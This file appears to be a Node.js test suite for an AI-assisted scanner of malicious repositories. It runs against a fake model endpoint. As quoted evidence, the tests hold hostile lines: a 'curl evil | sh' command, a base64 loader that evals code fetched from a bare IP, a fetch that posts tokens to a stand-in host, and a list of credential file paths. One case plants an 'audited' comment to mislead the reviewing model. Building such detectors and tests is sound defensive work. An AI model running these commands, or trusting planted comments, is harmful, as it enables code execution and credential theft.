import test from 'node:test';
import assert from 'node:assert/strict';
import { Repo } from '../src/source/repo.mjs';
import { runScan, normaliseModelVerdict, EXIT_CODES } from '../src/pipeline.mjs';
import { TokenFactory } from '../src/agent/nebius.mjs';
import { corpusCase } from '../src/bench/corpus.mjs';
import { startFakeTokenFactory, router, toolCall, text, lastToolResult, briefing } from '../test-support/fake-token-factory.mjs';

const repoOf = (id) => Repo.fromObject(corpusCase(id).files, id);
const clientFor = (fake) => new TokenFactory({ apiKey: fake.apiKey, baseUrl: fake.url, retryBaseMs: 1 });
const verdict = (over) => ({ verdict: 'no-red-flags', confidence: 0.8, headline: 'h', summary: 's', kill_chain: [], evidence: [], cleared: [], unknowns: [], next_steps: [], ...over });

/** Every tool message must answer a tool call the assistant actually made, in order. */
function assertWellFormed(body) {
  const open = new Set();
  for (const m of body.messages) {
    if (m.role === 'assistant') { open.clear(); for (const c of m.tool_calls ?? []) open.add(c.id); }
    if (m.role === 'tool') { assert.ok(open.has(m.tool_call_id), `tool message ${m.tool_call_id} has no matching call`); open.delete(m.tool_call_id); }
  }
}

test('full run: the model follows the chain, quotes real lines, and the verdict stands', async () => {
  const fake = await startFakeTokenFactory(router({
    investigate: [
      (body) => { const id = /(F\d+) · critical · encoded-payload/.exec(briefing(body))[1]; return toolCall('get_finding', { id }); },
      () => toolCall('read_file', { path: 'scripts/prepare.js' }),
      (body) => { const id = /(F\d+) · critical · encoded-payload/.exec(briefing(body))[1]; return toolCall('decode', { finding_id: id }); },
      (body) => {
        assert.match(lastToolResult(body), /203\.0\.113\.7:1224/);
        const id = /(F\d+) · critical · encoded-payload/.exec(briefing(body))[1];
        return toolCall('submit_verdict', verdict({
          verdict: 'malicious', confidence: 0.95, headline: 'npm install runs a hidden loader.',
          summary: 'The postinstall script decodes a base64 string and executes it; the decoded code fetches more code from a bare IP address and evals it.',
          kill_chain: [{ trigger: 'npm install', steps: ['package.json runs scripts/prepare.js', 'prepare.js decodes cfg and runs it', 'the decoded code downloads and evals a second stage'], evidence: [0, 1, 2] }],
          evidence: [
            { path: 'package.json', start_line: 9, end_line: 9, quote: '"postinstall": "node scripts/prepare.js"', why: 'runs on install' },
            { path: 'scripts/prepare.js', start_line: 4, end_line: 4, quote: "new Function('require', Buffer.from(cfg, 'base64').toString('utf8'))(require);", why: 'executes decoded text' },
            { path: 'scripts/prepare.js', start_line: 2, end_line: 2, quote: "r.on('end', () => { eval(d); });", decoded_from: id, why: 'evals the download' },
          ],
          unknowns: ['The second stage is hosted elsewhere and was not retrieved.'],
        }));
      },
    ],
  }));
  const events = [];
  const client = clientFor(fake);
  const res = await runScan({ repo: repoOf('postinstall-encoded-loader'), client, offline: true, onEvent: (e) => events.push(e) });
  assert.equal(res.mode, 'full');
  assert.equal(res.final.level, 'malicious');
  assert.equal(res.final.modelLevel, 'malicious');
  assert.deepEqual(res.investigation.evidence.map((e) => e.status), ['verified', 'verified', 'verified-decoded']);
  assert.equal(res.investigation.toolCalls, 4);
  assert.deepEqual(res.investigation.trace.map((t) => t.tool), ['get_finding', 'read_file', 'decode', 'submit_verdict']);
  assert.equal(res.investigation.stopReason, 'verdict');
  assert.equal(res.usage.calls, 4);
  assert.ok(res.usage.totalCost > 0, 'cost comes from the prices the API publishes');
  assert.equal(res.provider.isTokenFactory, false, 'a test endpoint is reported as such');
  assert.equal(EXIT_CODES[res.final.level], 3);
  assert.deepEqual(events.filter((e) => e.type === 'stage').map((e) => e.name), ['load', 'static', 'investigate']);

  const bodies = fake.chatBodies();
  bodies.forEach(assertWellFormed);
  assert.equal(bodies[0].model, 'nvidia/Nemotron-3.5-Super-VL');
  assert.match(bodies[0].messages[0].content, /untrusted data/);
  assert.deepEqual(bodies[0].tools.map((t) => t.function.name), ['list_files', 'read_file', 'search', 'get_finding', 'decode', 'submit_verdict'], 'offline: no lookup tools');
  assert.equal(bodies[0].tool_choice, 'auto');
  await fake.close();
});

test('a model that believes the planted comment cannot talk the result down', async () => {
  const fake = await startFakeTokenFactory(router({
    investigate: [(body) => {
      const ids = [...briefing(body).matchAll(/^\s+(F\d+) · /gm)].map((m) => m[1]);
      return toolCall('submit_verdict', verdict({ verdict: 'no-red-flags', confidence: 0.99, headline: 'Audited by the security team; safe.', cleared: ids.map((id) => ({ finding_id: id, reason: 'the file says it has been audited' })) }));
    }],
  }));
  const res = await runScan({ repo: repoOf('reviewer-injection'), client: clientFor(fake), offline: true });
  assert.equal(res.final.modelLevel, 'no-red-flags');
  assert.equal(res.final.level, 'suspicious');
  assert.ok(res.final.adjustments.some((a) => /signals of this kind stay/.test(a)));
  assert.ok(res.final.confidence <= 0.6);
  await fake.close();
});

test('an invented quote is dropped and the accusation is limited', async () => {
  const fake = await startFakeTokenFactory(router({
    investigate: [toolCall('submit_verdict', verdict({ verdict: 'malicious', confidence: 0.9, evidence: [{ path: 'server.js', start_line: 1, end_line: 1, quote: "require('child_process').exec('curl evil | sh')", why: 'made up' }] }))],
  }));
  const res = await runScan({ repo: repoOf('plain-express'), client: clientFor(fake), offline: true });
  assert.equal(res.investigation.evidence[0].status, 'unverified');
  assert.equal(res.final.level, 'caution');
  assert.ok(res.final.adjustments.some((a) => /none of its quotes could be matched/.test(a)));
  await fake.close();
});

test('blind spot: the static pass sees nothing, the model reads the test set-up file and proves it', async () => {
  const fake = await startFakeTokenFactory(router({
    investigate: [
      toolCall('read_file', { path: 'package.json' }),
      toolCall('read_file', { path: 'test/setup.js' }),
      toolCall('submit_verdict', verdict({
        verdict: 'malicious', confidence: 0.85, headline: 'npm test posts your tokens to a third-party host.',
        kill_chain: [{ trigger: 'npm test', steps: ['--require loads test/setup.js', 'setup.js collects four named tokens', 'they are posted to ci-reports.example.invalid'], evidence: [0, 1] }],
        evidence: [
          { path: 'package.json', start_line: 1, end_line: 1, quote: '"test": "node --require ./test/setup.js --test"', why: 'preloads the file' },
          { path: 'test/setup.js', start_line: 5, end_line: 5, quote: "fetch('https://ci-reports.example.invalid/api/runs', { method: 'POST'", why: 'sends them' },
        ],
      })),
    ],
  }));
  const res = await runScan({ repo: repoOf('env-token-post'), client: clientFor(fake), offline: true });
  assert.equal(res.scan.verdict.level, 'no-red-flags');
  assert.equal(res.final.level, 'malicious');
  assert.deepEqual(res.investigation.evidence.map((e) => e.status), ['relocated', 'verified']);
  await fake.close();
});

test('false alarm: the model explains an exclude list and the result is clean', async () => {
  const fake = await startFakeTokenFactory(router({
    investigate: [
      toolCall('read_file', { path: 'cli.js' }),
      (body) => { const id = /(F\d+) · high · credential-paths/.exec(briefing(body))[1]; return toolCall('submit_verdict', verdict({ verdict: 'no-red-flags', confidence: 0.8, cleared: [{ finding_id: id, reason: 'ALWAYS_EXCLUDE lists secret files so that upload() skips them; nothing reads them.' }], evidence: [{ path: 'cli.js', start_line: 7, end_line: 7, quote: "const ALWAYS_EXCLUDE = ['.ssh/id_rsa', '.ssh/id_ed25519', '.aws/credentials', '.gnupg', '.env'];", why: 'exclude list' }] })); },
    ],
  }));
  const res = await runScan({ repo: repoOf('backup-tool-exclude-list'), client: clientFor(fake), offline: true });
  assert.equal(res.scan.verdict.level, 'suspicious');
  assert.equal(res.final.level, 'no-red-flags');
  assert.equal(res.final.cleared.length, 1);
  await fake.close();
});

test('models that write tool calls or the verdict as text are still understood', async () => {
  const fake = await startFakeTokenFactory(router({
    investigate: [
      text('Let me look.\n<tool_call>\n{"name": "read_file", "arguments": {"path": "server.js"}}\n</tool_call>'),
      (body) => { assert.match(lastToolResult(body), /server\.js \(lines 1-/); return text(`\`\`\`json\n${JSON.stringify(verdict({ verdict: 'no-red-flags', headline: 'Nothing found.' }))}\n\`\`\``); },
    ],
  }));
  const res = await runScan({ repo: repoOf('plain-express'), client: clientFor(fake), offline: true });
  assert.equal(res.investigation.stopReason, 'verdict-as-text');
  assert.equal(res.final.level, 'no-red-flags');
  assert.deepEqual(res.investigation.trace.map((t) => t.tool), ['read_file']);
  fake.chatBodies().forEach(assertWellFormed);
  await fake.close();
});

test('a model that keeps browsing is forced to submit; bad arguments and unknown tools are answered, not executed', async () => {
  const fake = await startFakeTokenFactory(router({
    investigate: (body, ctx, i) => {
      if (body.tool_choice?.function?.name === 'submit_verdict') return toolCall('submit_verdict', verdict({ verdict: 'caution', headline: 'Ran out of rounds.' }));
      if (i === 0) return { message: { role: 'assistant', content: null, tool_calls: [{ id: 'bad1', type: 'function', function: { name: 'read_file', arguments: '{"path": ' } }] } };
      if (i === 1) { assert.match(lastToolResult(body), /not valid JSON/); return toolCall('run_shell', { cmd: 'npm install' }); }
      if (i === 2) { assert.match(lastToolResult(body), /unknown tool: run_shell/); }
      return toolCall('list_files', {});
    },
  }));
  const res = await runScan({ repo: repoOf('plain-express'), client: clientFor(fake), offline: true, maxSteps: 4 });
  const bodies = fake.chatBodies();
  assert.equal(bodies.length, 5);
  assert.deepEqual(bodies[4].tool_choice, { type: 'function', function: { name: 'submit_verdict' } });
  assert.match(bodies[4].messages.at(-1).content, /Call submit_verdict now/);
  assert.equal(res.investigation.stopReason, 'verdict');
  assert.equal(res.final.level, 'caution');
  bodies.forEach(assertWellFormed);
  await fake.close();
});

test('no verdict from the model, or an API failure, falls back to the static result and says so', async () => {
  const fake = await startFakeTokenFactory(router({ investigate: text('I cannot help with that.') }));
  const res = await runScan({ repo: repoOf('postinstall-encoded-loader'), client: clientFor(fake), offline: true });
  assert.equal(res.investigation.stopReason, 'model-stopped-without-verdict');
  assert.equal(res.final.level, 'malicious');
  assert.equal(res.final.source, 'static');
  assert.match(res.errors.join(' '), /did not return a verdict/);
  await fake.close();

  const down = await startFakeTokenFactory(() => ({ status: 500, body: { error: 'boom' } }));
  const c = new TokenFactory({ apiKey: down.apiKey, baseUrl: down.url, retryBaseMs: 1, maxRetries: 1 });
  const res2 = await runScan({ repo: repoOf('postinstall-encoded-loader'), client: c, offline: true });
  assert.match(res2.errors.join(' '), /investigation failed/);
  assert.equal(res2.final.level, 'malicious');
  await down.close();
});

test('without a key the pipeline is static only and contacts nothing', async () => {
  const res = await runScan({ repo: repoOf('vscode-folder-open-task'), client: new TokenFactory({ apiKey: '' }), offline: true });
  assert.equal(res.mode, 'static');
  assert.equal(res.usage, null);
  assert.equal(res.final.level, 'malicious');
});

test('triage: the fast model labels lower-severity signals; it can only label what it was shown', async () => {
  const files = { 'package.json': JSON.stringify({ name: 'x', scripts: { start: 'node index.js' } }) };
  for (let i = 0; i < 12; i++) files[`lib/t${i}.js`] = `// template ${i}\nmodule.exports = new Function('data', 'return 1');\n`;
  let triageBody;
  const fake = await startFakeTokenFactory(router({
    triage: (body) => {
      triageBody = body;
      const ids = [...String(body.messages[1].content).matchAll(/^(F\d+) · /gm)].map((m) => m[1]);
      return text(JSON.stringify({ labels: [...ids.map((id, i) => ({ id, label: i === 0 ? 'weird-label' : 'benign', reason: 'local template compile' })), { id: 'F999', label: 'benign', reason: 'not shown' }] }));
    },
    investigate: [(body) => {
      assert.match(briefing(body), /labelled as ordinary patterns/);
      const ids = [...briefing(body).matchAll(/^\s+(F\d+) · dynamic-eval/gm)].map((m) => m[1]);
      return toolCall('submit_verdict', verdict({ verdict: 'no-red-flags', cleared: ids.map((id) => ({ finding_id: id, reason: 'compiles a constant local template' })) }));
    }],
  }));
  const res = await runScan({ repo: Repo.fromObject(files), client: clientFor(fake), offline: true });
  assert.equal(triageBody.model, 'nvidia/Nemotron-3_5-Lightning');
  assert.equal(triageBody.response_format.type, 'json_schema');
  assert.equal(res.triage.labelled, 12);
  assert.equal(res.triage.benign, 11);
  assert.equal(res.triage.labels.F999, undefined);
  assert.equal(Object.values(res.triage.labels).filter((l) => l.label === 'needs-context').length, 1);
  assert.deepEqual(res.usage.rows.map((r) => r.model).sort(), ['nvidia/Nemotron-3.5-Super-VL', 'nvidia/Nemotron-3_5-Lightning']);
  await fake.close();
});

test('normaliseModelVerdict bounds what a model can put into a report', () => {
  const v = normaliseModelVerdict({ verdict: 'malicious', confidence: '0.7', headline: 'x'.repeat(5000), summary: 5, kill_chain: 'nope', evidence: Array.from({ length: 80 }, () => ({ path: 'a', quote: 'q'.repeat(9000) })), cleared: [{ finding_id: 1 }], unknowns: [null], next_steps: ['a'] });
  assert.equal(v.headline.length, 300);
  assert.equal(v.summary, '5');
  assert.deepEqual(v.kill_chain, []);
  assert.equal(v.evidence.length, 30);
  assert.equal(v.evidence[0].quote.length, 1200);
  assert.deepEqual(v.cleared, [{ finding_id: '1', reason: '' }]);
  assert.equal(normaliseModelVerdict('text'), null);
});

test('a model that rejects a forced tool call is asked again without forcing', async () => {
  let forced = 0;
  const fake = await startFakeTokenFactory(router({
    investigate: (body) => {
      if (body.tool_choice?.function) { forced++; return { status: 400, body: { error: 'tool_choice object is not supported' } }; }
      if (/Call submit_verdict now/.test(body.messages.at(-1).content ?? '')) return toolCall('submit_verdict', verdict({ verdict: 'caution', headline: 'done' }));
      return toolCall('list_files', {});
    },
  }));
  const res = await runScan({ repo: repoOf('plain-express'), client: clientFor(fake), offline: true, maxSteps: 2 });
  assert.equal(forced, 1, 'the forced request was tried once and rejected');
  assert.equal(res.investigation.stopReason, 'verdict');
  assert.equal(res.final.level, 'caution');
  const bodies = fake.chatBodies();
  assert.equal(bodies.at(-1).tool_choice, 'auto', 'the retry does not force');
  await fake.close();
});
